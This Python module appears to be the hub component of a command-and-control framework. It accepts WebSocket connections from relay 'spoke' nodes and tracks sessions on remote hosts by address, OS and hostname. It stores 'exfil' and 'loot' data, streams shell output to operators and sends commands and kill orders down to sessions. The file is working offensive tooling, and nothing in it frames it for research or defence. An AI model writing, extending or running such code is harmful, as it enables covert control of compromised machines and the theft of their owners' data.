"""
Hub-side spoke manager.

When GREVIKT_ROLE=hub (the default), this module accepts inbound WebSocket
connections from spoke nodes.  Each spoke authenticates with the shared
SPOKE_SECRET, then streams events up (session_new, session_closed, exfil,
loot, heartbeat) and receives commands down (command, kill_session).
"""

import asyncio
import hmac
import json
import time

from fastapi import WebSocket, WebSocketDisconnect

# spoke_id → active WebSocket connection
connected_spokes: dict[str, WebSocket] = {}

# spoke_id → live metadata dict (mirrors the DB row, updated in memory)
spoke_info: dict[str, dict] = {}

# spoke IDs that are draining — refuse new sessions, keep existing ones
drained_spokes: set[str] = set()


async def disconnect_spoke(spoke_id: str) -> bool:
    """Close the WS for a spoke; normal cleanup runs in handle_spoke_connection."""
    ws = connected_spokes.get(spoke_id)
    if ws is None:
        return False
    try:
        await ws.close(code=1001, reason="admin disconnect")
    except Exception:
        pass
    return True


def set_drain(spoke_id: str, drain: bool) -> None:
    if drain:
        drained_spokes.add(spoke_id)
    else:
        drained_spokes.discard(spoke_id)


def is_drained(spoke_id: str) -> bool:
    return spoke_id in drained_spokes


def _auth(secret: str) -> bool:
    from .state import SPOKE_SECRET
    if not SPOKE_SECRET:
        return False
    return hmac.compare_digest(secret, SPOKE_SECRET)


async def handle_spoke_connection(ws: WebSocket, spoke_id: str, secret: str):
    await ws.accept()
    if not _auth(secret):
        await ws.close(code=4001, reason="unauthorized")
        return

    from . import database as db
    from .state import broadcast_live

    connected_spokes[spoke_id] = ws
    now = int(time.time())
    spoke_info[spoke_id] = {
        "id": spoke_id,
        "connected_at": now,
        "last_seen": now,
        "session_count": 0,
        "online": True,
    }
    await db.upsert_spoke(spoke_id, status="online", last_seen=now)
    await broadcast_live({"type": "spoke_status", "spoke_id": spoke_id, "online": True})
    print(f"[spoke] connected: {spoke_id}")

    try:
        while True:
            try:
                raw = await asyncio.wait_for(ws.receive_text(), timeout=90.0)
            except asyncio.TimeoutError:
                # Client missed heartbeat window — close and let it reconnect
                break
            msg = json.loads(raw)
            spoke_info[spoke_id]["last_seen"] = int(time.time())
            await _dispatch(spoke_id, msg)
    except WebSocketDisconnect:
        pass
    except Exception as e:
        print(f"[spoke] error from {spoke_id}: {e}")
    finally:
        connected_spokes.pop(spoke_id, None)
        spoke_info.pop(spoke_id, None)
        from . import database as db2
        from .state import broadcast_live as bl
        await db2.upsert_spoke(spoke_id, status="offline")
        await db2.mark_spoke_sessions_offline(spoke_id)
        await bl({"type": "spoke_status", "spoke_id": spoke_id, "online": False})
        print(f"[spoke] disconnected: {spoke_id}")


async def _dispatch(spoke_id: str, msg: dict):
    mtype = msg.get("type", "")

    if mtype == "heartbeat":
        from . import database as db
        now = int(time.time())
        info = spoke_info.get(spoke_id, {})
        info["last_seen"] = now
        for field in ("cpu_pct", "mem_pct", "uptime_s", "version"):
            if field in msg:
                info[field] = msg[field]
        spoke_info[spoke_id] = info
        await db.upsert_spoke(spoke_id, last_seen=now)
        return

    from . import database as db
    from .state import broadcast_live, session_watchers

    if mtype == "session_new":
        if spoke_id in drained_spokes:
            return  # draining — refuse new sessions
        s = msg.get("data", {})
        sid = s.get("id")
        if not sid:
            return
        await db.upsert_remote_session(
            session_id=sid,
            user_id=s.get("user_id", "unknown"),
            spoke_id=spoke_id,
            addr=s.get("addr", ""),
            os_type=s.get("os", ""),
            hostname=s.get("hostname", ""),
            connected_at=s.get("connected_at", int(time.time())),
        )
        cnt = spoke_info[spoke_id].get("session_count", 0) + 1
        spoke_info[spoke_id]["session_count"] = cnt
        await db.upsert_spoke(spoke_id, session_count=cnt)
        await broadcast_live({
            "type": "session_new",
            "id": sid,
            "addr": s.get("addr", ""),
            "os": s.get("os", ""),
            "hostname": s.get("hostname", ""),
            "connected_at": s.get("connected_at", int(time.time())),
            "via": "remote",
            "spoke_id": spoke_id,
            "active": True,
        })

    elif mtype == "session_closed":
        sid = msg.get("session_id")
        if not sid:
            return
        await db.mark_session_disconnected(sid)
        cnt = max(0, spoke_info[spoke_id].get("session_count", 1) - 1)
        spoke_info[spoke_id]["session_count"] = cnt
        await db.upsert_spoke(spoke_id, session_count=cnt)
        await broadcast_live({"type": "session_closed", "id": sid})

    elif mtype == "session_update":
        sid = msg.get("session_id")
        data = msg.get("data", {})
        if sid and data:
            await db.update_spoke_session(sid, data)
            await broadcast_live({"type": "session_update", "id": sid, **data})

    elif mtype == "exfil":
        data = msg.get("data", {})
        if not data.get("session"):
            return
        await db.insert_remote_exfil(spoke_id=spoke_id, data=data)
        await broadcast_live({"type": "exfil", "spoke_id": spoke_id, **data})

    elif mtype == "loot":
        data = msg.get("data", {})
        sid = data.get("session_id", "")
        ltype = data.get("type", "unknown")
        raw_json = json.dumps(data.get("parsed", {}))
        try:
            await db.insert_loot(sid, ltype, raw_json, source_file=data.get("source", ""))
        except Exception:
            pass

    elif mtype == "shell_output":
        sid = msg.get("session_id")
        output = msg.get("output", "")
        watchers = session_watchers.get(sid, set())
        dead = set()
        for watcher_ws in list(watchers):
            try:
                await watcher_ws.send_json({
                    "type": "shell_output",
                    "session_id": sid,
                    "output": output,
                })
            except Exception:
                dead.add(watcher_ws)
        watchers.difference_update(dead)


async def send_command(spoke_id: str, session_id: str, cmd: str, arg: str = "") -> bool:
    ws = connected_spokes.get(spoke_id)
    if ws is None:
        return False
    try:
        await ws.send_text(json.dumps({
            "type": "command",
            "session_id": session_id,
            "cmd": cmd,
            "arg": arg,
        }))
        return True
    except Exception:
        connected_spokes.pop(spoke_id, None)
        return False


async def kill_session_on_spoke(spoke_id: str, session_id: str) -> bool:
    ws = connected_spokes.get(spoke_id)
    if ws is None:
        return False
    try:
        await ws.send_text(json.dumps({
            "type": "kill_session",
            "session_id": session_id,
        }))
        return True
    except Exception:
        return False


def get_spoke_list() -> list[dict]:
    return list(spoke_info.values())
